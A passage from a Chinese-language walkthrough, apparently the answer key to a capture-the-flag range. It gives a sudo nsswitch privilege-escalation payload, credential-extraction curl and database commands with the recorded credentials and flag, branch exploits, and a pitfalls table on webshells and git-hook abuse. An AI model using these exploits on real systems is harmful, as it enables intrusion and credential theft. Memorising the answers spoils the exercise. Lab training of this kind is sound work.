           sudo: account validation failure, is your account locked?     ← 正常现象，见下
           sudo: a password is required
AFTER      -rw------- 1 wsbackup wsbackup 3008  /home/wsbackup/cred_export_0930.tar.gz.enc
ROOTPROOF  uid=0(root) gid=1001(wsbackup) groups=1001(wsbackup)
           V8-ROOT-DELIVERED
EUIDFILE   euid=0
IDFILE     uid=1001(wsbackup)
```

> ⚠️ **`sudo: account validation failure` / `a password is required` 是正常现象，不是失败。**
> 因为 nsswitch 被换成 `passwd: /woot1337`，sudo 解析调用者身份时必定失败并回落到密码提示——
> **但 dlopen 就发生在这次身份解析里，payload 在报错之前就已经执行完了。**
> 判断成败看 `~/root-proof.txt` 和 `~/cred_export_0930.tar.gz.enc`，不要看 sudo 的退出信息。
>
> `/tmp/woot-id` 仍显示 `wsbackup` 也是正常的：constructor 里那条
> `system("id > /tmp/woot-id")` 在提权**之前**执行，属于保留的旧取证格式。

### 9.3 原理（为什么这样能拿到 root）

修复后的 constructor 反汇编：

```c
if (geteuid() != 0) return;                    // 只在已 euid==0（sudo 触发）时继续
fopen("/tmp/woot-euid"); fwrite("euid=0");     // 取证
system("id > /tmp/woot-id 2>&1");              // 提权前，仍以 wsbackup 跑
setresuid(0, 0, 0);                            // ★ 关键：真实 uid 也置 0
system("cp /backup/bastion/cred_export/cred_export_0930.tar.gz.enc ~/ && "
       "chown wsbackup:wsbackup ~/cred_export_0930.tar.gz.enc && chmod 600 ... && "
       "id > ~/root-proof.txt && echo V8-ROOT-DELIVERED >> ~/root-proof.txt");
```

**为什么要 `setresuid(0,0,0)` 而不是只靠 euid=0**：`system()` 会 fork `/bin/sh`（dash），
dash 按 POSIX 在 **ruid != euid** 时把权限降回 ruid。老版本只有 euid=0、ruid 还是 1001，
所以 payload 里的命令全部以 `wsbackup` 执行、拷不动 `0700 root` 的目录。
把 **真实 uid 也设成 0** 之后，dash 不再降权，后续命令就以 root 运行。

---

## 10. P6 —— 终局 mTLS

前提：§9 已把加密包投递到 `~/cred_export_0930.tar.gz.enc`（600, wsbackup 可读）。

```bash
cd ~; mkdir ce; openssl enc -d -aes-256-cbc -md sha256 \
    -pass pass:<CRED_EXPORT_PASS> -in cred_export_0930.tar.gz.enc -out ce/ce.tgz
tar xzf ce/ce.tgz -C ce      # → client.crt / client.key / ca.crt

C="--cert ce/client.crt --key ce/client.key --cacert ce/ca.crt"
A=https://<AUDIT>:8443

# ① 取 data_owner 凭据
curl -sk $C $A/api/creds
# → {"account":"data_owner:<pw>@<DBCORE>:3306","db":"mysql","hint":"core_prod.secret_vault"}

# ② 顺序锁：先读 root 会被拒
curl -sk $C -o /tmp/rr -w 'http=%{http_code} ' -X POST $A/flagctl/read-root; cat /tmp/rr
# → http=428 {"err":"submit-data first"}        ★ 顺序锁实测成立

# ③ 用 data_owner 连 db-core 取数据凭证
TOK=$(mariadb -h <DBCORE> -u data_owner -p<pw> -N -B \
      -e 'select vault_data from core_prod.secret_vault' core_prod)      # 67 字符

# ④ 提交（JSON body 需要引号 → 用 printf 生成，别在命令行里直接写引号）
printf '{"token":"%s"}' "$TOK" > /tmp/body.json
curl -sk $C -X POST -H 'Content-Type: application/json' --data @/tmp/body.json $A/flagctl/submit-data
# → {"ok":true,"msg":"data token accepted; proceed to read-root"}

# ⑤ 再读
curl -sk $C -X POST $A/flagctl/read-root
# → {"audit_package":"<root-flag>"}            ★ root-flag
```

**本轮实测完整输出**：

```
① {"account":"data_owner:5d0b046496e648c60816@10.204.30.82:3306","db":"mysql","hint":"core_prod.secret_vault"}
② http=428 {"err":"submit-data first"}
③ token_len=67
④ {"ok":true,"msg":"data token accepted; proceed to read-root"}
⑤ {"audit_package":"7b076eb8325ecab1a895641c0c2d5c2e79f3a50a0899749555cb7698375b2cb2"}
```

> **证书无 SAN**（服务端只有 `CN=audit-export`），所有 curl 必须带 `-k`，
> 否则主机名校验失败。

---

## 11. 分支线（非必经）

| 分支 | 状态 | 说明 |
|---|---|---|
| [V2] Langflow 免认证 | ✅ 实测 | `curl http://<LANGFLOW>:7860/api/v1/auto_login` → **零凭据**返回可用 `access_token`（1.10.2）。可作第二 dev 立足点 |
| [V4] kkFileView SSRF | ✅ 实测 | 需经 app1 转发；注意设计说"眼睛只能看到蜜罐" |
| [V7] app2 heapdump | ✅ 实测 | 需经 app1 转发；JVM 堆里有 db-core 凭据 |
| [V6] Metabase SQLi | ✅ 实测 | 不在主线 |
| 服务清单 `?w=services` | ✅ | 匿名可读，**真假混排**：monitor / backup-mgmt 两条指向蜜罐 |

---

## 12. 踩坑速查表（按"会卡多久"排序）

| # | 现象 | 真相 |
|---|---|---|
| 1 | hook 跑了但没有任何产出 | 少 `unset GIT_QUARANTINE_PATH`，`git update-ref` 被 git 的 quarantine 保护拦下 |
| 2 | 页面显示 "There has been a critical error" | PHP 8 下 `$_GET[c]` 是未定义常量 → 写 `$_GET[chr(99)]` 或带引号 |
| 3 | 命令执行了很多遍 / 后台任务起了十几份 | pearcmd 写的 webshell 里 payload 出现 **12 次**，必须加 `isset` 守卫 |
| 4 | 命令跑到一半就断了 | base64 里的 `+` 在 query 里被解成空格 → 命令走 POST body |
| 5 | 长命令/长 payload 直接 504，且重试后副作用重复 | WAF 对超时请求会**重试**；长 payload 必须分块 + 幂等（用 `>` 覆盖，不要 `>>` 追加） |
| 6 | app1 探测 prodsvc 全部 DROP | app1 是 **busybox、无 bash**，`/dev/tcp` 不可用 → 假阴性 |
| 7 | Jenkins 构建"卡住"永远不结束 | `ssh -f` 后台进程继承了 stdout → 加 `</dev/null >/dev/null 2>&1` |
| 8 | API token 拿去调 API 全 401 | 页面上列的是 token 的 **sha1**，明文只在生成闪现里 → 用 `POST /api/v1/users/<u>/tokens` |
| 9 | 想往 gogs 仓库放新文件，API 一直 404 | 0.14.2 contents API **不支持新建**，只能改已存在的文件或走真实 push |
| 10 | 构建排队不动 | Jenkins 只有 **2 个 executor**，且匿名**不能取消构建**（stop → 403） |
| 11 | 证书校验失败 | 证书**无 SAN**，只能 `-k` / `openssl s_client` |
| 12 | `?w=sso&ticket=` 401 | 只有 `/sso/login?ticket=` 有效，且 ticket **一次性** |
| 13 | 拿 `B4ckup!Svc#25` 连 db-old 失败 | 这是**蜜标 + 过期台账**的双陷阱，真实口令在 `.bash_history` |
| 14 | 用 master 里的 VPN 配置拿到旧凭据 | 必须用 **`materials` tag**（master 会被 CI 投毒改掉） |
| 15 | `资产导出.csv` 的"旧备份段"连不通 | `10.50.50.0/24 已停用` 是**刻意保留的过期拓扑**（2026-10-14 后仅此一处是故意线索，监控中心地址已渲染真实 IP） |
| 16 | 协作者推 ops-scripts master 被拒 `remote rejected` | **2026-10-14 起 master 有守卫**：HTTP 通道一律拒；正路 = 穿越 hook 拿 git 用户 → 容器内本地协议推（§6.4） |
| 17 | 注册后 hook 页一直 404，等再久也没用 | v6 起 `allow_git_hook` 只发给**建了穿越组织的用户**——先做 §6.3 的穿越步骤，再等 30-60s |
| 18 | 按旧版答案"等 30 秒直接写 hook"走不通 | 那是 v2 捷径，2026-10-14 起已封死（§6.3.2 存档说明） |
| 19 | `woot-usage.txt` 说"不可靠/已过时"就放弃了 | 那是**诱饵文案**——`.so` 的交付行为没变（§9.2），布局要自己研究 CVE 原理 |

---

